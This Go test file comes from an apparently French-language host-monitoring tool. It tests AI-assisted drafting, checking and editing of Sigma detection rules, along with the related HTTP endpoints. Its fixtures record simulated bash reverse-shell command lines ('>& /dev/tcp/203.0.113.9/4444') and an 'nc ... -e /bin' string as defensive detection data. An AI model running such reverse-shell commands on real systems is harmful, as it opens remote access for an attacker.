package server

import (
	"bytes"
	"context"
	"database/sql"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"boitenoire/internal/proto"
	"boitenoire/internal/sigma"
)

// fakeLLM joue llama.cpp : il rend ces réponses l'une après l'autre, puis la dernière.
func fakeLLM(t *testing.T, answers ...string) (*AI, *[]string) {
	t.Helper()
	var asked []string
	h := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		if r.URL.Path != "/v1/chat/completions" || r.Header.Get("Authorization") != "Bearer cle" {
			t.Errorf("demande inattendue : %s %v", r.URL, r.Header)
		}
		a := answers[min(len(asked), len(answers)-1)]
		asked = append(asked, string(b))
		json.NewEncoder(w).Encode(map[string]any{"choices": []any{map[string]any{"finish_reason": "stop", "message": message{"assistant", a}}}})
	}))
	t.Cleanup(h.Close)
	ai, err := NewAI(h.URL, "essai", "cle", 5*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	return ai, &asked
}

func attack(t *testing.T) *Store {
	t.Helper()
	s, _ := newStore(t, "a")
	b := batch("1", "m")
	b.SentAt = t0 + 60000
	b.Procs = []proto.Proc{
		{ID: 1, PID: 1, Exe: "/usr/sbin/nginx", Cmd: "nginx", User: "www", Start: t0, Exec: true},
		{ID: 2, PID: 2, Parent: 1, Exe: "/bin/bash", Cmd: `bash -c 'ls *.txt >& /dev/tcp/203.0.113.9/4444'`, User: "www", Start: t0 + 1, End: t0 + 10, Exec: true},
		{ID: 3, PID: 3, Parent: 2, Exe: "/bin/bash", Cmd: `bash -c 'ls a.txt >& /dev/tcp/198.51.100.1/1'`, User: "www", Start: t0 + 2, End: t0 + 10, Exec: true},
		{ID: 4, PID: 4, Parent: 2, Exe: "/bin/bash", Cmd: "bash", Start: t0 + 2, End: t0 + 10},
	}
	b.Conns = []proto.Conn{
		{ID: 1, Proto: "tcp", LAddr: "10.0.0.5", LPort: 5000, RAddr: "203.0.113.9", RPort: 4444, Proc: 2, Start: t0 + 2},
		{ID: 2, Proto: "tcp", LAddr: "10.0.0.5", LPort: 5001, RAddr: "203.0.113.9", RPort: 4444, Proc: 2, Start: t0 + 3},
	}
	ingest(t, s, 1, b)
	return s
}

const goodDraft = `{"titre":"Shell: \"distant\"\ncondition: x","description":"d","conditions":[
 {"champ":"Image","comparaison":"finit_par","valeurs":["/bash"]},
 {"champ":"CommandLine","comparaison":"contient","valeurs":["ls *.txt"]},
 {"champ":"CommandLine","comparaison":"contient","valeurs":["/dev/tcp/","/dev/udp/"]}],
 "gravite":"high","attack":["attack.t1059.004","T1059: n'importe quoi"],"fausses_alertes":[]}`

func TestDraftFromProcess(t *testing.T) {
	s := attack(t)
	o := Origin{Host: 1, Proc: 2}
	l, err := s.line(context.Background(), o)
	if err != nil {
		t.Fatal(err)
	}
	wrong := strings.Replace(goodDraft, "/bash", "/zsh", 1)
	ai, asked := fakeLLM(t, "<think>{hum}</think>```json\n"+wrong+"\n```", goodDraft)
	src, err := ai.Draft(context.Background(), l)
	if err != nil {
		t.Fatal(err)
	}
	if len(*asked) != 2 || !strings.Contains((*asked)[1], "Image finit_par /zsh") {
		t.Errorf("la condition fausse n'a pas été signalée au modèle : %d demandes", len(*asked))
	}
	r, err := sigma.Parse([]byte(src))
	if err != nil || r.Support != sigma.Full || r.Level != "high" || r.Title != `Shell: "distant" condition: x` || len(r.Tags) != 1 {
		t.Fatalf("%v %+v\n%s", err, r, src)
	}
	// L'étoile de la commande est du texte : a.txt ne doit pas être reconnu.
	c, err := s.CheckDraft(context.Background(), src, o, t0-1000, t0+60000)
	if err != nil || !c.Match || c.Others != 0 {
		t.Errorf("%v %+v", err, c)
	}
	c, _ = s.CheckDraft(context.Background(), strings.Replace(src, `ls \*.txt`, "ls *.txt", 1), o, t0-1000, t0+60000)
	if !c.Match || c.Others != 1 || c.Procs[0].ID != 3 {
		t.Errorf("avec un joker : %+v", c)
	}
	if c, _ = s.CheckDraft(context.Background(), windowsRule, o, t0, t0+1); c.Error == "" {
		t.Error("règle pour Windows acceptée")
	}
	if c, _ = s.CheckDraft(context.Background(), portRule, o, t0, t0+1); c.Error != "" || c.Match {
		t.Errorf("règle réseau sur un programme : %+v", c)
	}
}

func TestDraftFromConnection(t *testing.T) {
	s := attack(t)
	o := Origin{Host: 1, Proc: 2, Conn: 1}
	l, err := s.line(context.Background(), o)
	if err != nil {
		t.Fatal(err)
	}
	ai, asked := fakeLLM(t, `{"titre":"t","description":"d","conditions":[{"champ":"DestinationPort","comparaison":"egal","valeurs":["4444"]},{"champ":"Initiated","comparaison":"egal","valeurs":["true"]}],"gravite":"low","attack":[],"fausses_alertes":["x"]}`)
	src, err := ai.Draft(context.Background(), l)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains((*asked)[0], "SourcePort") {
		t.Error("le port source, qui change à chaque fois, est proposé au modèle")
	}
	c, err := s.CheckDraft(context.Background(), src, o, t0-1000, t0+60000)
	if err != nil || !c.Match || c.Others != 1 || c.Conns[0].ID != 2 {
		t.Errorf("%v %+v\n%s", err, c, src)
	}
}

func TestSaveDraft(t *testing.T) {
	s, _ := newStore(t)
	importAll(t, s, shellRule)
	id, err := s.SaveDraft(portRule, "essai")
	if err != nil {
		t.Fatal(err)
	}
	l, _ := s.SigmaRules(context.Background())
	if len(l) != 2 || l[0].ID != id || l[0].Made != "essai" || l[1].Made != "" {
		t.Errorf("%+v", l)
	}
	for _, src := range []string{strings.Replace(shellRule, "nginx", "autre", 1), "title: x", portRule + "---\n" + shellRule} {
		if _, err := s.SaveDraft(src, "essai"); err == nil {
			t.Errorf("enregistrée :\n%s", src)
		}
	}
	if src, _ := s.SigmaSource(context.Background(), l[1].ID); src != shellRule {
		t.Error("une règle importée a été remplacée")
	}
}

func TestDraftHTTP(t *testing.T) {
	s := attack(t)
	if err := s.SetPassword("un mot de passe"); err != nil {
		t.Fatal(err)
	}
	var h http.Handler
	cookie := "x"
	do := func(method, path, body string) (int, map[string]any) {
		r := httptest.NewRequest(method, path, strings.NewReader(body))
		r.AddCookie(&http.Cookie{Name: cookieName, Value: cookie})
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		if c := w.Result().Cookies(); len(c) > 0 {
			cookie = c[0].Value
		}
		var m map[string]any
		json.NewDecoder(bytes.NewReader(w.Body.Bytes())).Decode(&m)
		return w.Code, m
	}
	login := func() { do("POST", "/api/login", `{"password":"un mot de passe"}`) }

	h = (&Server{Store: s}).Handler()
	login()
	if c, _ := do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`); c == 200 {
		t.Error("rédaction possible sans IA")
	}
	if _, m := do("GET", "/api/hosts", ""); m["ai"] != "" {
		t.Errorf("IA annoncée : %v", m["ai"])
	}

	// Modifier une règle ne demande pas d'IA.
	importAll(t, s, portRule)
	edit, _ := json.Marshal(map[string]any{"rule": ruleIDs(t, s)[0], "source": portRule + "level: low\n"})
	if c, m := do("POST", "/api/sigma/save", string(edit)); c != 200 {
		t.Errorf("modification : %d %v", c, m)
	}
	if c, m := do("POST", "/api/sigma/check", `{"host":1,"from":1,"to":2,"source":"title: x"}`); c != 200 || m["error"] == "" {
		t.Errorf("contrôle : %d %v", c, m)
	}
	if c, _ := do("POST", "/api/sigma/save", `{"source":"title: x"}`); c != 400 {
		t.Errorf("nouvelle règle sans IA : %d", c)
	}

	ai, _ := fakeLLM(t, goodDraft)
	h, cookie = (&Server{Store: s, AI: ai}).Handler(), "x"
	for _, p := range [][2]string{{"POST", "draft"}, {"GET", "draft"}, {"POST", "draft/cancel"}, {"POST", "check"}, {"POST", "save"}} {
		if c, _ := do(p[0], "/api/sigma/"+p[1], "{}"); c != 401 {
			t.Errorf("%s sans session : %d", p[1], c)
		}
	}
	login()
	if c, _ := do("POST", "/api/sigma/draft", `{"host":1,"proc":4}`); c != 404 {
		t.Errorf("règle à partir d'un fork : %d", c)
	}
	wait := func(id any) map[string]any {
		for range 100 {
			if _, m := do("GET", "/api/sigma/draft?id="+id.(string), ""); m["done"] == true {
				return m
			}
			time.Sleep(20 * time.Millisecond)
		}
		t.Fatal("rédaction sans fin")
		return nil
	}
	_, m := do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	if m = wait(m["id"]); m["error"] != "" || !strings.Contains(m["source"].(string), "CommandLine|contains") {
		t.Errorf("%v", m)
	}
	body, _ := json.Marshal(map[string]any{"source": m["source"]})
	if c, m := do("POST", "/api/sigma/save", string(body)); c != 200 || m["id"] == nil {
		t.Errorf("enregistrement : %d %v", c, m)
	}
	if c, _ := do("POST", "/api/sigma/save", string(body)); c != 400 {
		t.Errorf("enregistrée deux fois : %d", c)
	}

	// Modèle injoignable, puis trop lent.
	ai.url = "http://127.0.0.1:1/v1/chat/completions"
	_, m = do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	if m = wait(m["id"]); !strings.Contains(m["error"].(string), "injoignable") {
		t.Errorf("%v", m)
	}
	stuck := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { io.ReadAll(r.Body); <-r.Context().Done() }))
	defer stuck.Close()
	ai.url, ai.wait = stuck.URL, 50*time.Millisecond
	_, m = do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	if m = wait(m["id"]); !strings.Contains(m["error"].(string), "BN_AI_TIMEOUT") {
		t.Errorf("%v", m)
	}
	ai.wait = time.Minute
	_, m = do("POST", "/api/sigma/draft", `{"host":1,"proc":2}`)
	id := m["id"].(string)
	do("POST", "/api/sigma/draft/cancel", `{"id":"`+id+`"}`)
	if m = wait(id); m["error"] == "" {
		t.Error("rédaction annulée mais toujours là")
	}
}

func TestNewAI(t *testing.T) {
	for in, want := range map[string]string{
		"http://127.0.0.1:8080":                    "http://127.0.0.1:8080/v1/chat/completions",
		"http://127.0.0.1:8080/":                   "http://127.0.0.1:8080/v1/chat/completions",
		"http://h/v1/":                             "http://h/v1/chat/completions",
		"https://h/llm/v1/chat/completions":        "https://h/llm/v1/chat/completions",
		"127.0.0.1:8080":                           "",
		"http://127.0.0.1:8080      # commentaire": "",
	} {
		a, err := NewAI(in, "", "", time.Minute)
		if want == "" && err == nil || want != "" && (err != nil || a.url != want) {
			t.Errorf("%q : %+v %v", in, a, err)
		}
	}
	if a, err := NewAI("", "x", "", 0); a != nil || err != nil || a.name() != "" {
		t.Error("sans adresse, il ne doit pas y avoir d'IA")
	}
}

// Une base d'avant les règles créées ici doit s'ouvrir, et garder ses règles.
func TestOldRulesTable(t *testing.T) {
	dir := t.TempDir()
	db, err := sql.Open("sqlite", filepath.Join(dir, "boitenoire.db"))
	if err != nil {
		t.Fatal(err)
	}
	if _, err := db.Exec(`CREATE TABLE sigma_rules(id INTEGER PRIMARY KEY AUTOINCREMENT, uid TEXT NOT NULL UNIQUE, src TEXT NOT NULL, imported INTEGER NOT NULL);
		INSERT INTO sigma_rules(uid, src, imported) VALUES('a', ?, 1)`, shellRule); err != nil {
		t.Fatal(err)
	}
	db.Close()
	for range 2 {
		s, err := OpenStore(dir)
		if err != nil {
			t.Fatal(err)
		}
		if l, err := s.SigmaRules(context.Background()); err != nil || len(l) != 1 || l[0].Made != "" {
			t.Errorf("%v %+v", err, l)
		}
		s.Close()
	}
}

func TestWithoutIP(t *testing.T) {
	for in, want := range map[string]string{
		"/dev/tcp/203.0.113.9/4444":   "/dev/tcp/",
		"nc 203.0.113.9 4444 -e /bin": " 4444 -e /bin",
		"203.0.113.9":                 "203.0.113.9",
		"python3.11 -m http":          "python3.11 -m http",
	} {
		if got := withoutIP(in); got != want {
			t.Errorf("%q : %q, attendu %q", in, got, want)
		}
	}
}

func TestEditRule(t *testing.T) {
	s := attack(t)
	importAll(t, s, shellRule, portRule, fileRule)
	l, _ := s.SigmaRules(context.Background())
	id := map[string]int64{}
	for _, r := range l {
		id[r.Title] = r.ID
	}
	shell, port := id["Shell lancé par un serveur web"], id["Port 4444"]
	mine := strings.Replace(shellRule, "level: high", "level: low", 1)
	if err := s.EditRule(shell, mine); err != nil {
		t.Fatal(err)
	}
	// portRule n'a pas d'id : changer son titre ne doit pas la dédoubler à l'import.
	if err := s.EditRule(port, strings.Replace(portRule, "Port 4444", "Port suspect", 1)); err != nil {
		t.Fatal(err)
	}
	for name, src := range map[string]string{"invalide": "title: x", "identifiant pris": strings.Replace(mine, "AAAA", "ffff", 1)} {
		if err := s.EditRule(shell, src); !errors.As(err, new(errDraft)) {
			t.Errorf("%s : %v", name, err)
		}
	}
	if err := s.EditRule(99, mine); !errors.As(err, new(errDraft)) {
		t.Errorf("règle inconnue : %v", err)
	}
	if r := importAll(t, s, shellRule, portRule, fileRule+"level: low\n"); r.Kept != 2 || r.Updated != 1 || r.Added != 0 {
		t.Errorf("réimport : %+v", r)
	}
	if src, _ := s.SigmaSource(context.Background(), shell); src != mine {
		t.Error("la modification a été perdue à l'import")
	}

	// Une règle faite ici n'a pas d'autre éditeur : un import la remplace.
	own := strings.Replace(shellRule, "AAAA", "bbbb", 1)
	n, err := s.SaveDraft(own, "essai")
	if err != nil {
		t.Fatal(err)
	}
	if err := s.EditRule(n, own+"status: test\n"); err != nil {
		t.Fatal(err)
	}
	if r := importAll(t, s, own); r.Updated != 1 {
		t.Errorf("import d'une règle créée ici : %+v", r)
	}
	for _, r := range ruleList(t, s) {
		if r.ID == n && (r.Made != "essai" || r.Edited != "") || r.ID == shell && r.Edited == "" {
			t.Errorf("%+v", r)
		}
	}

	// Sans ligne de départ, tout est compté ; sans machine, rien.
	any := strings.Replace(portRule, "Image|endswith: /nc", "Image|endswith: /bash", 1)
	c, err := s.CheckDraft(context.Background(), any, Origin{Host: 1}, t0-1000, t0+60000)
	if err != nil || c.Others != 2 || c.Match {
		t.Errorf("%v %+v", err, c)
	}
	if c, err = s.CheckDraft(context.Background(), any, Origin{}, t0-1000, t0+60000); err != nil || c.Others != 0 || c.Support != "full" {
		t.Errorf("%v %+v", err, c)
	}
}

func ruleList(t *testing.T, s *Store) []SigmaRule {
	t.Helper()
	l, err := s.SigmaRules(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	return l
}
